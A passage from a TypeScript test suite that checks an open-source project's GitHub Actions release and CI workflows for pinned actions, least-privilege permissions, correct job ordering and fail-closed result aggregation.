    expect(loops[1]).toBe(loops[0]);
    expect(loops[0]).toContain(`for context in ${REQUIRED_CONTEXTS.join(" ")}; do\n`);
    expect(sourcePreviewWorkflow).toContain('git rev-list --first-parent FETCH_HEAD | grep -qx "$TARGET_COMMIT"');
    expect(sourcePreviewWorkflow).not.toContain("merge-base --is-ancestor");
    expect(sourcePreviewWorkflow).toContain('test "$(git rev-parse HEAD)" = "$TARGET_COMMIT"');
    const directory = mkdtempSync(join(tmpdir(), "openlup-preview-checks-"));
    try {
      const gh = join(directory, "gh");
      writeFileSync(gh, '#!/bin/sh\n[ "$1" = api ] && [ "$3" = --jq ] || exit 1\ncontext=${2#*check_name=}\ncontext=${context%%&*}\nexec jq -r "$4" "$ANSWERS/$context.json"\n');
      chmodSync(gh, 0o755);
      const run = (conclusion: string | null, slug: string | null = "github-actions") => ({ name: "test", status: "completed", app: slug === null ? null : { slug }, conclusion });
      const states: Array<[string, unknown[]]> = [
        ["one success", [run("success")]], ["two successes", [run("success"), run("success")]], ["another app's failure next to a success", [run("success"), run("failure", "another-ci")]],
        ["no run", []], ["another app's success only", [run("success", "another-ci")]], ["a run without an app", [run("success", null)]],
        ["a failure among successes", [run("success"), run("failure")]], ["a failure next to another app's success", [run("failure"), run("success", "another-ci")]],
        ["an unfinished run", [run(null)]], ["a skipped run", [run("skipped")]], ["a cancelled run", [run("cancelled")]],
      ];
      const environment = Reflect.get(process, "env") as NodeJS.ProcessEnv;
      const verdicts = states.map(([name, testRuns]) => {
        const answers = Object.fromEntries(REQUIRED_CONTEXTS.map((context) => [context, context === "test" ? testRuns : [run("success")]]));
        for (const [context, runs] of Object.entries(answers)) writeFileSync(join(directory, `${context}.json`), JSON.stringify({ total_count: runs.length, check_runs: runs }));
        const shell = spawnSync("bash", ["-e", "-o", "pipefail", "-c", loops[0]!], { env: { ...environment, PATH: `${directory}:${environment.PATH}`, ANSWERS: directory, GITHUB_REPOSITORY: "openlup/openlup", TARGET_COMMIT: "a".repeat(40) }, encoding: "utf8", timeout: 10_000 });
        const gate = Object.values(answers).every((runs) => contextPassed({ total_count: runs.length, check_runs: runs }));
        expect(shell.status === 0, `${name}: ${shell.stderr}`).toBe(gate);
        return gate;
      });
      expect(new Set(verdicts), "the states cover both verdicts").toEqual(new Set([true, false]));
    } finally {
      rmSync(directory, { recursive: true, force: true });
    }
  });

  it("checks the target before the approval request and cuts a source snapshot with no package", () => {
    const jobs = [...(sourcePreviewWorkflow.split("\njobs:\n")[1] ?? "").matchAll(/^ {2}([a-z][a-z-]*):$/gmu)].map((match) => match[1]);
    expect(jobs).toEqual(["preflight", "release"]);
    const preflight = workflowJob("preflight", sourcePreviewWorkflow);
    const release = workflowJob("release", sourcePreviewWorkflow);
    const checks = ['git rev-list --first-parent FETCH_HEAD | grep -qx "$TARGET_COMMIT"', "for context in dco typecheck install-proof test self-check gitleaks; do"];
    for (const [job, ordered] of [[preflight, checks], [release, [...checks, "source-preview-release.ts prepare", "secrets.OPENLUP_RELEASE_APP_PRIVATE_KEY"]]] as const) {
      const positions = ordered.map((step) => job.indexOf(step));
      expect(positions.every((position) => position >= 0), positions.join(",")).toBe(true);
      expect(positions).toEqual([...positions].sort((a, b) => a - b));
    }
    expect(preflight).not.toMatch(/OPENLUP_RELEASE_APP|permission-contents: write|source-preview-release\.ts|npm ci/u);
    expect(release).toContain("needs: preflight");
    expect(sourcePreviewWorkflow).not.toMatch(/packages:check|npm publish|OPENLUP_NPM_STAGE|source-preview-release\.ts packages/u);
  });

  it("pins actions and uses an environment App token for tag and release writes", () => {
    const uses = [...sourcePreviewWorkflow.matchAll(/uses: [^@\n]+@([^\s#]+)/gu)].map((match) => match[1]);
    expect(uses).toHaveLength(4);
    expect(uses.every((sha) => /^[a-f0-9]{40}$/u.test(sha))).toBe(true);
    expect(sourcePreviewWorkflow).toContain("secrets.OPENLUP_RELEASE_APP_PRIVATE_KEY");
    expect(sourcePreviewWorkflow).toContain("vars.OPENLUP_RELEASE_APP_CLIENT_ID");
    expect(sourcePreviewWorkflow).toContain("repositories: openlup\n          permission-contents: write\n          permission-administration: read");
    for (const name of ["Create the exact annotated tag with the release identity", "Create the draft prerelease", "Publish the immutable prerelease with the release identity"]) {
      const step = sourcePreviewWorkflow.split(`      - name: ${name}\n`)[1]?.split("      - name:")[0];
      expect(step).toContain("GH_TOKEN: ${{ steps.release-identity.outputs.token }}");
    }
    expect(sourcePreviewWorkflow).toContain("contents: read\n      checks: read\n      attestations: read\n");
    expect(sourcePreviewWorkflow).not.toMatch(/id-token: write|attestations: write|attest-build-provenance|gh release upload|openlup-source-receipt/u);
    expect(sourcePreviewWorkflow).not.toMatch(/--clobber|git push.*--force|--method DELETE/u);
  });

  it("verifies the previous attestation, checks the draft before publishing and verifies the attested release afterward", () => {
    const steps = ['gh release verify "openlup-source-preview/$((PREVIEW_NUMBER - 1))"', "source-preview-release.ts prepare", "Create the exact annotated tag", 'gh api --method POST "repos/$GITHUB_REPOSITORY/releases"', "source-preview-release.ts check-draft", "gh api --method PATCH", "source-preview-release.ts verify", 'gh release verify "openlup-source-preview/$PREVIEW_NUMBER"'];
    const positions = steps.map((step) => sourcePreviewWorkflow.indexOf(step));
    expect(positions.every((position) => position >= 0)).toBe(true);
    expect(positions).toEqual([...positions].sort((a, b) => a - b));
    expect(sourcePreviewWorkflow).toContain('git/ref/tags/$tag" --jq .object.sha');
    expect(sourcePreviewWorkflow).toContain('--rawfile body "$RELEASE_OUTPUT_DIR/notes.md"');
    expect(sourcePreviewWorkflow).toContain('echo "RELEASE_ID=$draft_id" >> "$GITHUB_ENV"');
    expect(sourcePreviewWorkflow).toContain('repos/$GITHUB_REPOSITORY/releases/$RELEASE_ID" --input -');
    expect(sourcePreviewWorkflow).toContain('printf \'{"draft":false}\'');
    expect(sourcePreviewWorkflow.match(/immutable-releases/gu)).toHaveLength(2);
    expect(sourcePreviewWorkflow).toContain("Recovery requires the maintainer");
  });
});
describe("complete public CI", () => {
  it("keeps lint fatal after installation and never filters the diagnostic root command", () => {
    const typecheck = workflowJob("typecheck");
    expect(workflowCommands(workflowJob("reuse-gate"))).toEqual(["node scripts/public-ci-reuse.mjs"]);
    expect(workflowCommands(workflowJob("scope-gate"))).toEqual([
      "node scripts/ci-test-scope.mjs --workflow-outputs",
      'node scripts/public-ci-reuse.mjs --write-pr-tree "$RUNNER_TEMP/pr-tested-tree.json"',
    ]);
    expect(workflowJob("scope-gate")).not.toContain("npm ci");
    expect(workflowJob("scope-gate")).toContain("          fetch-depth: 0\n");
    expect(workflowJob("scope-gate")).toContain("          package-manager-cache: false\n");
    for (const noInstallJob of ["dco", "self-check"]) {
      expect(workflowJob(noInstallJob)).not.toContain("npm ci");
      expect(workflowJob(noInstallJob)).toContain("          package-manager-cache: false\n");
    }
    expect(typecheck).toContain("uses: actions/cache/restore@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0");
    expect(typecheck).toContain("if: needs.reuse-gate.outputs.reuse != 'true' && (github.event_name != 'push' || github.ref != 'refs/heads/main')");
    expect(typecheck).toContain("if: needs.reuse-gate.outputs.reuse != 'true' && github.event_name == 'push' && github.ref == 'refs/heads/main'");
    expect(typecheck).toContain("uses: actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0");
    expect(typecheck).toContain(".context/scratch/tsc");
    expect(typecheck).toContain(".context/scratch/eslint");
    expect(typecheck).toContain("OPENLUP_ESLINT_SYNTAX_CACHE: '1'");
    expect(typecheck).toContain("OPENLUP_TYPECHECK_CI_CACHE: '1'");
    const typecheckSeed = workflowJob("typecheck-cache-seed");
    expect(typecheckSeed).toContain("github.event_name == 'push' && github.ref == 'refs/heads/main' && needs.reuse-gate.result == 'success' && needs.reuse-gate.outputs.reuse == 'true'");
    expect(typecheckSeed).toContain("uses: actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0");
    expect(typecheckSeed).toContain(".context/scratch/eslint");
    expect(typecheckSeed).toContain("OPENLUP_ESLINT_SYNTAX_CACHE: '1'");
    expect(typecheckSeed).toContain("OPENLUP_TYPECHECK_CI_CACHE: '1'");
    const selfCheck = workflowJob("self-check");
    expect(selfCheck).toContain("uses: actions/cache/restore@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0");
    expect(selfCheck).toContain("if: github.event_name != 'push' || github.ref != 'refs/heads/main'");
    expect(selfCheck).toContain("if: github.event_name == 'push' && github.ref == 'refs/heads/main'");
    expect(workflow).not.toMatch(/^\s+if:\s+!/mu);
    expect(selfCheck).toContain("uses: actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0");
    expect(selfCheck).toContain("packages/ui/smoke/neutrality.ts");
    expect(selfCheck).toContain("packages/core/scripts/neutrality-*.ts");
    expect(selfCheck).toContain("OPENLUP_NEUTRALITY_CACHE_DIR: ${{ runner.temp }}/openlup-cache/neutrality-v1");
    expect(workflowCommands(typecheck)).toEqual(["npm ci --ignore-scripts --prefer-offline --no-audit --fund=false", "npm run lint", "npm run oss:published-tree -- --typecheck"]);
    expect(workflowCommands(workflowJob("test-prep"))).toEqual([
      "npm ci --ignore-scripts --prefer-offline --no-audit --fund=false",
      "mkdir -p .context/scratch && node scripts/ci-test-scope.mjs",
      "node scripts/build-packages-incremental.mjs",
      "node scripts/ci-vitest-shard.mjs --total 10 --plan-out .context/scratch/ci-vitest-shard-plan.json",
    ]);
    expect(workflowCommands(workflowJob("test-full-shard"))).toEqual([
      "npm ci --ignore-scripts --prefer-offline --no-audit --fund=false",
      'echo "$GH_TOKEN" | docker login ghcr.io -u "$GH_ACTOR" --password-stdin',
      "node scripts/ci-vitest-shard.mjs --shard ${{ matrix.shard }} --total 10 --plan .context/scratch/ci-vitest-shard-plan.json --skip-pretest",
    ]);
    expect(PUBLIC_TEST_COMMAND).toBe("node scripts/run-vitest.mjs run");
    expect(workflow).not.toMatch(/--exclude|continue-on-error|\|\|\s*true|set \+e/u);
    const config = readFileSync(join(ROOT, "vitest.config.ts"), "utf8");
    expect(config).toContain("src/**/*.{test,spec}.ts");
  });
  it("runs the pgTAP command on Node 24 without a workspace install or the Supabase CLI", () => {
    const job = workflowJob("pgtap");
    expect(job).not.toMatch(/npm ci|install-supabase|setup-cli|supabase /u);
    expect(job).toContain("node-version: 24.24.0");
  });
  it("runs the non-required managed-services matrix legs on Node 24 with registry login and a fail-closed aggregator", () => {
    const legJob = workflowJob("managed-services-leg");
    expect(legJob).toContain("    needs: [reuse-gate, scope-gate]\n");
    expect(legJob).toContain("needs.scope-gate.outputs.run_managed_services != 'false'");
    expect(legJob).toContain("    runs-on: ubuntu-24.04-arm\n");
    expect(legJob).toContain("    timeout-minutes: 15\n");
    expect(legJob).toContain("      fail-fast: false\n");
    expect(legJob).toContain("        legs: ['fenced-stock', 'restore,fenced-cloudsql', 'replay,fenced-provided']\n");
    expect(legJob).toContain("package-manager-cache: false");
    expect(legJob).not.toMatch(/npm ci|actions\/cache|install-supabase|setup-cli|supabase /u);
    expect(legJob).toContain("          OPENLUP_TEST_FENCED_RESTORE: '1'\n          MANAGED_SERVICES_LEGS: ${{ matrix.legs }}\n        run: node scripts/public-ci-managed-services.mjs --legs \"$MANAGED_SERVICES_LEGS\"");
    const aggJob = workflowJob("managed-services");
    expect(aggJob).toContain("    needs: [reuse-gate, scope-gate, managed-services-leg]\n");
    expect(aggJob).toContain("needs.scope-gate.outputs.run_managed_services != 'false'");
    expect(aggJob).toContain("    runs-on: ubuntu-latest\n");
    expect(aggJob).toContain("    timeout-minutes: 2\n");
    expect(aggJob).not.toMatch(/packages: read|docker login|npm ci|actions\/cache/u);
    expect(aggJob).toContain("      - name: Require all managed-services legs to succeed\n");
    expect(aggJob).toContain("          LEGS_RESULT: ${{ needs.managed-services-leg.result }}\n        run: test \"$LEGS_RESULT\" = \"success\"");
    expect(workflowJob("test")).not.toContain("managed-services");
  });
  it("limits registry authentication to non-reused image-pull jobs with read permissions", () => {
    expect(workflow.split("\njobs:\n")[0]).toContain("permissions:\n  contents: read\n  actions: read\n");
    expect(workflow.match(/packages: read/gu)).toHaveLength(6);
    expect(workflow.match(/docker login/gu)).toHaveLength(6);
    const fixture = workflowJob("install-fixture");
    expect(fixture).toContain("    permissions:\n      contents: read\n      actions: read\n    steps:\n");
    expect(fixture).not.toMatch(/docker login|GH_TOKEN|^ {4}services:/mu);
    for (const [name, command] of [["test-full-shard", "node scripts/ci-vitest-shard.mjs"], ["pgtap", "node scripts/public-ci-pgtap.mjs"], ["managed-services-leg", "node scripts/public-ci-managed-services.mjs --legs \"$MANAGED_SERVICES_LEGS\""], ["blob-s3", "npm run test:hosted -- server/adapters/s3/objectStorageConformance.test.ts"], ["install-packages", "node --experimental-strip-types scripts/packages/required-package-gates.ts"], ["install-browser", "node --experimental-strip-types scripts/starter-browser-ci.mjs"]]) {
      const job = workflowJob(name);
      expect(job).toContain("    permissions:\n      contents: read\n      actions: read\n      packages: read\n");
      const login = job.split("      - name: Authenticate GitHub Container Registry pulls\n")[1]?.split(/(?=^ {6}- )/mu)[0];
      if (name === "install-packages") {
        expect(login).toContain("        if: needs.install-pack.outputs.run_package_gates != 'false'\n");
      } else {
        expect(login).not.toContain("        if: ");
      }
      expect(login).toContain("        env:\n          GH_TOKEN: ${{ github.token }}\n          GH_ACTOR: ${{ github.actor }}\n");
      expect(login.split("run:")[1]).not.toContain("${{");
      expect(login).toContain('run: echo "$GH_TOKEN" | docker login ghcr.io -u "$GH_ACTOR" --password-stdin');
      const step = name === "install-browser" ? job.indexOf("      - name: Starter database browser journeys\n") : 0;
      expect(step).toBeGreaterThanOrEqual(0);
      expect(job.indexOf(`run: ${command}`, step)).toBeGreaterThan(job.indexOf("docker login"));
      expect(job).not.toContain("    services:");
    }
    const packages = workflowJob("install-packages");
    expect(packages.indexOf("docker login")).toBeLessThan(packages.indexOf('image="$(node --input-type=module'));
  });
  it("installs no Supabase CLI and checks neutrality against the event base", () => {
    expect(workflow).not.toMatch(/supabase\/setup-cli|install-supabase-cli|supabase start|supabase test/u);
    expect(workflow).toContain("run: node scripts/public-ci-pgtap.mjs");
    expect(workflow).toContain("github.event.pull_request.base.sha || github.event.merge_group.base_sha || github.event.before");
    expect(workflow).toContain('run: node scripts/public-ci-neutrality.mjs --base-commit "$NEUTRALITY_BASE_COMMIT"');
    expect(workflow).toContain("run: node --experimental-strip-types packages/ui/smoke/neutrality.ts");
  });
  it("uses complete root discovery and removes the redundant selector command", () => {
    const manifest = JSON.parse(readFileSync(join(ROOT, "package.json"), "utf8")) as { scripts: Record<string, string> };
    expect(manifest.scripts.test).toBe(PUBLIC_TEST_COMMAND);
    expect(manifest.scripts).not.toHaveProperty("test:required");
    expect(manifest.scripts).not.toHaveProperty("pretest:required");
    expect(workflowCommands(workflowJob("install-pack"))).toEqual([
      "npm ci --ignore-scripts --prefer-offline --no-audit --fund=false",
      'npm run packages:check -- --cold --out "$RUNNER_TEMP/package-gates"',
    ]);
    expect(workflowCommands(workflowJob("install-packages"))).toEqual([
      "node scripts/public-ci-dependencies.mjs",
      "npm ci --ignore-scripts --prefer-offline --no-audit --fund=false",
      "npm run build",
      "npm run build:public-reference",
      'echo "$GH_TOKEN" | docker login ghcr.io -u "$GH_ACTOR" --password-stdin',
      'node --experimental-strip-types scripts/packages/required-package-gates.ts --packages "$RUNNER_TEMP/package-gates" --expected-commit "$(git rev-parse HEAD)"',
      'node --experimental-strip-types scripts/packages/guide-tutorial.ts --page packages/core/docs/guide/start/tutorial.md --packages "$RUNNER_TEMP/package-gates" --database-url "postgresql://postgres@127.0.0.1:$OPENLUP_PROOF_SERVICE_PORT/postgres"',
      "docker rm --force install-proof-postgres",
    ]);
    expect(workflowJob("install-packages")).toContain("          fetch-depth: 0\n");
    expect(workflowCommands(workflowJob("install-fresh-store"))).toEqual([
      "npm ci --ignore-scripts --prefer-offline --no-audit --fund=false",
      'node --experimental-strip-types scripts/packages/fresh-store-proof.ts --packages "$RUNNER_TEMP/package-gates" --expected-commit "$(git rev-parse HEAD)"',
    ]);
    expect(workflowJob("install-fresh-store")).not.toContain("fetch-depth: 0");
    expect(workflowJob("install-fresh-store")).not.toMatch(/postgres|npm run build/u);
  });
  it("partitions complete root discovery across exactly ten independent runners and fails closed", async () => {
    const prep = workflowJob("test-prep");
    const shard = workflowJob("test-full-shard");
    expect(shard).toContain("name: test-full-shard (${{ matrix.shard }}/10)");
    const eventFence = workflowJob("dco").split("\n").find(line => line.startsWith("    if:"))!;
    const pgtapFence = eventFence.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_pgtap != 'true' && needs.scope-gate.outputs.run_pgtap != 'false' && ");
    const prepFence = eventFence.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && ");
    const shardFence = eventFence.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.reuse-gate.outputs.reuse != 'true' && needs.test-prep.result == 'success' && ");
    expect(prep).toContain("needs: [reuse-gate, scope-gate]");
    expect(prep.split("\n").find(line => line.startsWith("    if:"))).toBe(prepFence);
    expect(prep).toContain("          fetch-depth: 0\n");
    expect(prep).toContain("          cache: npm\n");
    expect(prep).toContain("        env:\n          OPENLUP_VITEST_EXCLUDE_FILE: ${{ github.workspace }}/.context/scratch/ci-test-exclude.txt\n          OPENLUP_CI_DEDUP_PACKAGE_TESTS: ${{ needs.scope-gate.outputs.run_package_gates == 'true' && needs.reuse-gate.outputs.reuse_install_proof != 'true' && '1' || '0' }}");
    expect(prep).toContain("uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9");
    expect(prep).toContain("name: test-prep\n");
    const planStep = prep.split(/(?=^ {6}- )/mu).find(step => /run: node scripts\/ci-vitest-shard\.mjs/u.test(step));
    expect(planStep).toContain("        env:\n          OPENLUP_VITEST_EXCLUDE_FILE: ${{ github.workspace }}/.context/scratch/ci-test-exclude.txt");
    expect(prep.indexOf("run: node scripts/ci-vitest-shard.mjs --total 10 --plan-out")).toBeLessThan(prep.indexOf("uses: actions/upload-artifact@"));
    expect(prep).toContain("path: |\n            .context/scratch/ci-test-exclude.txt\n            .context/scratch/ci-vitest-shard-plan.json\n            packages/core/dist\n            packages/outbox/dist\n            packages/platform/dist\n");
    expect(prep).toContain("include-hidden-files: true\n          if-no-files-found: error\n          retention-days: 1");
    expect(shard).toContain("needs: [reuse-gate, test-prep]");
    expect(shard.split("\n").find(line => line.startsWith("    if:"))).toBe(shardFence);
    expect(workflowJob("test").split("\n").find(line => line.startsWith("    if:"))).toBe(eventFence.replace("${{ ", "${{ !cancelled() && "));
    expect(shard).toContain("    strategy:\n      fail-fast: ${{ github.event_name == 'merge_group' }}\n      max-parallel: 10\n      matrix:\n        shard: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]\n");
    expect(shard).not.toMatch(/include:|exclude:|continue-on-error|--(?:maxWorkers|pool|retry|testTimeout|hookTimeout|bail)/u);
    expect(shard).toContain("    runs-on: ubuntu-24.04-arm\n    timeout-minutes: 35\n");
    expect(shard).toContain("          fetch-depth: 0\n");
    expect(shard).toContain("          cache: npm\n");
    expect(shard).toContain("uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333");
    expect(shard).toContain("name: test-prep\n");
    const scopedStep = shard.split(/(?=^ {6}- )/mu).find(step => /run: node scripts\/ci-vitest-shard\.mjs/u.test(step));
    expect(scopedStep).toContain("        env:\n          OPENLUP_VITEST_EXCLUDE_FILE: ${{ github.workspace }}/.context/scratch/ci-test-exclude.txt");
    expect(scopedStep).toContain("          OPENLUP_NEUTRALITY_SEED_DIR: ${{ runner.temp }}/openlup-cache/neutrality-v1");
    expect(shard).toContain("uses: actions/cache/restore@55cc8345863c7cc4c66a329aec7e433d2d1c52a9");
    expect(shard).toContain("path: ${{ runner.temp }}/openlup-cache/neutrality-v1");
    expect(shard).not.toMatch(/^ {4}env:/mu);
    expect(shard.indexOf("uses: actions/download-artifact@")).toBeLessThan(shard.indexOf("run: node scripts/ci-vitest-shard.mjs"));
    expect(workflow).not.toMatch(/^ {2}test-full:$/mu);
    const aggregate = workflowJob("test");
    expect(aggregate).toContain("    name: test\n");
    expect(aggregate).toContain("    needs: [reuse-gate, scope-gate, test-full-shard, pgtap]\n");
    expect(aggregate).toContain("\n    timeout-minutes: 2\n");
    expect(aggregate).toContain("REUSE_RESULT: ${{ needs.reuse-gate.result }}");
    expect(aggregate).toContain("REUSE: ${{ needs.reuse-gate.outputs.reuse }}");
    expect(aggregate).toContain("REUSE_PGTAP: ${{ needs.reuse-gate.outputs.reuse_pgtap }}");
    expect(aggregate).toContain("RUN_PGTAP: ${{ needs.scope-gate.outputs.run_pgtap }}");
    expect(aggregate).toContain("SHARD_RESULT: ${{ needs.test-full-shard.result }}");
    expect(workflowJob("pgtap").split("\n").find(line => line.startsWith("    if:"))).toBe(pgtapFence);
    expect(aggregate).toContain("PGTAP_RESULT: ${{ needs.pgtap.result }}");
    const expectedTestCommand = '(test "$REUSE_RESULT" = "success" && test "$REUSE" = "true" && test "$SHARD_RESULT" = "skipped" && test "$PGTAP_RESULT" = "skipped") || (test "$SHARD_RESULT" = "success" && (test "$PGTAP_RESULT" = "success" || ( (test "$RUN_PGTAP" = "false" || (test "$REUSE_RESULT" = "success" && test "$REUSE_PGTAP" = "true")) && test "$PGTAP_RESULT" = "skipped")))';
    const commands = workflowCommands(aggregate);
    expect(commands).toEqual([expectedTestCommand]);
    const cases: WorkflowCase[] = [];
    for (const reuseResult of ["success", "skipped", "failure"]) {
      for (const reuse of ["true", "false", ""]) {
        for (const reusePgtap of ["true", "false", ""]) {
          for (const runPgtap of ["true", "false", ""]) {
            for (const shardResult of ["success", "failure", "skipped"]) {
              for (const pgtap of ["success", "failure", "skipped"]) {
                const env = { REUSE_RESULT: reuseResult, REUSE: reuse, REUSE_PGTAP: reusePgtap, RUN_PGTAP: runPgtap, SHARD_RESULT: shardResult, PGTAP_RESULT: pgtap };
                const pass = (reuseResult === "success" && reuse === "true" && shardResult === "skipped" && pgtap === "skipped")
                  || (shardResult === "success" && (pgtap === "success" || ((runPgtap === "false" || (reuseResult === "success" && reusePgtap === "true")) && pgtap === "skipped")));
                cases.push({ env, pass });
              }
            }
          }
        }
      }
    }
    await expectWorkflowCases(commands[0]!, cases);
  });
  it("requires package, starter, fixture and browser proof with explicit reuse and scope skips", async () => {
    const pack = workflowJob("install-pack"), packages = workflowJob("install-packages"), starter = workflowJob("install-starter"), browser = workflowJob("install-browser"), aggregate = workflowJob("install-proof");
    const fixture = workflowJob("install-fixture");
    const eventFence = workflowJob("dco").split("\n").find(line => line.startsWith("    if:"))!;
    const packFence = eventFence.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_install_proof != 'true' && ");
    const consumerFence = eventFence.replace("${{ ", "${{ !cancelled() && needs.install-pack.result == 'success' && ");
    const starterFence = eventFence.replace("${{ ", "${{ !cancelled() && needs.install-pack.result == 'success' && needs.install-pack.outputs.run_package_gates != 'false' && ");
    const browserFence = eventFence.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.install-pack.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_install_browser != 'true' && needs.install-pack.outputs.run_browser != 'false' && ");
    expect(pack.split("\n").find(line => line.startsWith("    if:"))).toBe(packFence);
    expect(packages.split("\n").find(line => line.startsWith("    if:"))).toBe(consumerFence);
    expect(starter.split("\n").find(line => line.startsWith("    if:"))).toBe(starterFence);
    expect(browser.split("\n").find(line => line.startsWith("    if:"))).toBe(browserFence);
    expect(fixture.split("\n").find(line => line.startsWith("    if:"))).toBe(browserFence);
    expect(aggregate.split("\n").find(line => line.startsWith("    if:"))).toBe(eventFence.replace("${{ ", "${{ !cancelled() && "));
    expect(pack).toContain([
      "outputs:",
      "      run_pack: ${{ needs.scope-gate.outputs.run_install_pack }}",
      "      run_reference_build: ${{ needs.scope-gate.outputs.run_reference_build }}",
      "      run_package_gates: ${{ needs.scope-gate.outputs.run_package_gates }}",
      "      run_browser: ${{ needs.scope-gate.outputs.run_install_browser }}",
    ].join("\n"));
    expect(pack).not.toContain("      reuse: ${{ needs.reuse-gate.outputs.reuse }}");
    expect(packages).toContain("needs: [install-pack]");
    expect(packages).not.toContain("needs.install-pack.outputs.reuse");
    expect(packages).toContain("OPENLUP_SKIP_STARTER_CONSUMER: '1'");
    expect(starter).toContain("needs: [install-pack]");
    expect(starter).not.toContain("needs.install-pack.outputs.reuse");
    expect(starter).not.toContain("scripts/public-ci-reuse.mjs");
    expect(starter).not.toMatch(/docker login|GH_TOKEN|^ {4}services:/mu);
    const depAuditStep = packages.split("      - name: Refuse newly introduced vulnerable dependencies\n")[1]?.split(/(?=^ {6}- )/mu)[0];
    expect(depAuditStep).not.toContain("        if:");
    expect(depAuditStep).not.toMatch(/run_(?:reference_build|package_gates|pack|browser|pgtap)/u);
    expect(browser).toContain("needs: [reuse-gate, install-pack]");
    expect(browser).not.toContain("needs.install-pack.outputs.reuse");
    expect(browser).not.toContain("scripts/public-ci-reuse.mjs");
    expect(browser).toContain("fail-fast: false\n      max-parallel: 8");
    expect(browser).toContain("groups: ['0', '10', '1', '2,4', '3,5', '6', '7,8', '9']");
    expect(aggregate).toContain("name: install-proof\n");
    expect(aggregate).toContain("needs: [reuse-gate, install-pack, install-packages, install-starter, install-browser, install-fixture, install-fresh-store]");
    expect(aggregate).toContain("\n    timeout-minutes: 2\n");
    expect(aggregate).toContain("REUSE_RESULT: ${{ needs.reuse-gate.result }}");
    expect(aggregate).toContain("REUSE: ${{ needs.reuse-gate.outputs.reuse }}");
    expect(aggregate).toContain("REUSE_INSTALL_PROOF: ${{ needs.reuse-gate.outputs.reuse_install_proof }}");
    expect(aggregate).toContain("REUSE_INSTALL_BROWSER: ${{ needs.reuse-gate.outputs.reuse_install_browser }}");
    expect(aggregate).toContain("PACK_RESULT: ${{ needs.install-pack.result }}");
    expect(aggregate).toContain("PACKAGE_RESULT: ${{ needs.install-packages.result }}");
    expect(aggregate).toContain("STARTER_RESULT: ${{ needs.install-starter.result }}");
    expect(aggregate).toContain("BROWSER_RESULT: ${{ needs.install-browser.result }}");
    expect(aggregate).toContain("FIXTURE_RESULT: ${{ needs.install-fixture.result }}");
    expect(aggregate).toContain("FRESH_STORE_RESULT: ${{ needs.install-fresh-store.result }}");
    expect(aggregate).toContain("RUN_PACKAGE_GATES: ${{ needs.install-pack.outputs.run_package_gates }}");
    expect(aggregate).toContain("RUN_BROWSER: ${{ needs.install-pack.outputs.run_browser }}");
    const command = aggregate.split("        run: |\n")[1]?.trim();
    expect(command).toBeTruthy();
    const cases: WorkflowCase[] = [];
    for (const reuseResult of ["success", "skipped", "failure"]) {
      for (const [reuse, reuseInstallProof] of [["true", "true"], ["true", "false"], ["false", "true"], ["false", "false"], ["", ""]] as const) {
        const reuseInstallBrowser = reuse === "true" || reuseInstallProof === "true" ? "true" : "false";
        for (const packed of ["success", "failure", "skipped"]) {
          for (const pkgs of ["success", "failure", "skipped"]) {
            for (const brw of ["success", "failure", "skipped"]) {
              for (const runBrowser of ["true", "false", ""]) {
                const reusedPackages = reuseResult === "success" && (reuse === "true" || reuseInstallProof === "true") && packed === "skipped" && pkgs === "skipped";
                const provedPackages = packed === "success" && pkgs === "success";
                const starterVariants = reusedPackages || provedPackages
                  ? [["success", "true"], ["success", ""], ["skipped", "false"], ["skipped", "true"], ["skipped", ""], ["failure", "true"], ["failure", "false"], ["cancelled", "true"]] as const
                  : [[pkgs, "true"]] as const;
                const freshStoreResults = reusedPackages || provedPackages ? ["success", "failure", "cancelled", "skipped", ""] : [pkgs];
                const fixtureResults = reusedPackages || provedPackages ? ["success", "failure", "cancelled", "skipped", ""] : [brw];
                for (const [starterResult, runPackageGates] of starterVariants) {
                  for (const freshStoreResult of freshStoreResults) {
                    for (const fixtureResult of fixtureResults) {
                      const env = { REUSE_RESULT: reuseResult, REUSE: reuse, REUSE_INSTALL_PROOF: reuseInstallProof, REUSE_INSTALL_BROWSER: reuseInstallBrowser,
                        PACK_RESULT: packed, PACKAGE_RESULT: pkgs,
                        STARTER_RESULT: starterResult, BROWSER_RESULT: brw, FIXTURE_RESULT: fixtureResult, FRESH_STORE_RESULT: freshStoreResult,
                        RUN_PACKAGE_GATES: runPackageGates, RUN_BROWSER: runBrowser };
                      const browserReused = reuseResult === "success" && reuseInstallBrowser === "true";
                      const proved = (status: string) => status === "success" || ((runBrowser === "false" || browserReused) && status === "skipped");
                      const provedPkgGate = (status: string) => status === "success" || (runPackageGates === "false" && status === "skipped");
                      const pass = (reusedPackages && starterResult === "skipped" && freshStoreResult === "skipped" && brw === "skipped" && fixtureResult === "skipped")
                        || (provedPackages && provedPkgGate(starterResult) && provedPkgGate(freshStoreResult) && proved(brw) && proved(fixtureResult));
                      cases.push({ env, pass });
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
    await expectWorkflowCases(command!, cases);
  }, 45_000);
  it("permits skipping install-browser and install-fixture when reuse_install_browser is true", async () => {
    const command = workflowJob("install-proof").split("        run: |\n")[1]?.trim();
